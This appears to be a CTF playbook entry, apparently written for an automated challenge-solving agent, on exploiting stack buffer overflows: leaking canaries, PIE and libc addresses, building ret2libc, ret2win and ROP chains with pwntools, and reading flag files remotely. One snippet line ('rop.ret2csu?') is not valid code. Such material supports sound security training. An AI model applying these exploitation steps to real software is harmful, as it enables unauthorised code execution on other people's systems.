---
id: pwn/stack-rop
title: Stack Overflow, Canary/PIE Leaks & ROP
domain: pwn
tags: [pwn, stack, bof, canary, pie, ret2libc, ret2win, rop, ret2csu, one_gadget, aslr]
triggers: [overflow, buffer, rip, canary, pie, ret2libc, rop, gadget, libc, stack, crash]
summary: Exploit stack buffer overflows with canary/PIE leaks, ret2libc/ret2win, ROP chains, and remote libc offsets.
---
# Stack Overflow, Canary/PIE Leaks & ROP

## 1. Establish Control
```python
from pwn import *
context.binary = elf = ELF('./chall')
context.log_level = 'debug'
io = remote(host, port)   # or process('./chall')
io.sendline(cyclic(300))
```
- Determine saved RIP offset with `cyclic_find`. Check stack alignment: x86_64 `system` needs 16-byte alignment; add a `ret` gadget if `movaps` crashes.
- Identify protections via `pwn/elf-triage`: No PIE + No canary -> direct ROP; PIE/canary -> leak first.

## 2. Leaking Canary & PIE
- **Canary**: if `printf`/`puts`/`write` is called with user buffer, read 8 bytes before saved RBP. Canary low byte is `0x00`. Use partial overwrite (byte-by-byte brute force) only if fork server keeps canary stable; otherwise leak in one shot.
- **PIE**: leak a return address or function pointer from stack; compute base = leak - known offset (`elf.sym['main']` or `elf.got['puts']`).
- **libc**: call `puts(elf.got['puts'])` then return to `main` (or a `vuln` loop), parse leak with `u64`, subtract `libc.sym['puts']`. If only remote libc hash is known, use known libc database offsets or brute-force last 12 bits for one_gadget.

```python
rop = ROP(elf)
rop.puts(elf.got['puts'])
rop.ret2csu?  # use rop.call if available
rop.main()
io.sendline(flat({offset: rop.chain()}))
leak = u64(io.recvline().strip().ljust(8, b'\x00'))
libc_base = leak - libc.sym['puts']
```

## 3. Build Final Chain
- `ret2win`: `flat({off: elf.sym['win']})` (watch for `win` calling `system("/bin/sh")` or reading flag).
- `ret2libc`: `base + libc.search(b'/bin/sh').__next__()` and `base + libc.sym['system']`; include `ret` for alignment.
- ROP chain via `ROP(elf)` / `ROP(libc)`; use `rop.find_gadget(['pop rdi','ret'])`.
- If `execve` syscall ROP is needed (seccomp), see `pwn/srop-seccomp`.
- Check for `win`/backdoor functions with `nm`, `strings`, `objdump -d | rg 'call.*system'`.

## 4. Remote Verification
- Run exploit twice locally with ASLR enabled (`setarch -R` off) to confirm leak stability.
- Connect remote, parse banner/leak with regex, send final payload, then send `cat /flag; cat /flag.txt; find / -maxdepth 3 -name '*flag*' 2>/dev/null`.
- If remote libc differs from provided one, compare `__libc_start_main`/`puts` offsets or use leak to identify via `libc-database` fingerprints (`readelf -n libc.so.6` build-id).

## 5. Common Failure Modes
- **`movaps` crash**: add `ret` before calling `system`.
- **Canary mismatch**: verify newline handling (`sendline` vs `send`), and whether the program reads exact bytes.
- **PIE base wrong**: check which function pointer you leaked; `puts@got` vs `main` offset must match the exact binary.
- **Input contains `\n`/`\x00`**: use `send` after leak, avoid `sendline` truncation.
- **Stack pivot needed**: use `leave; ret` with controlled RBP if overflow length is limited.

## Pitfalls
- Always save the final exploit script under `artifacts/exploit.py` and log the flag line in `facts.jsonl` with evidence.
- Do not brute-force canary byte-by-byte unless the service is fork-based (same canary per connection).
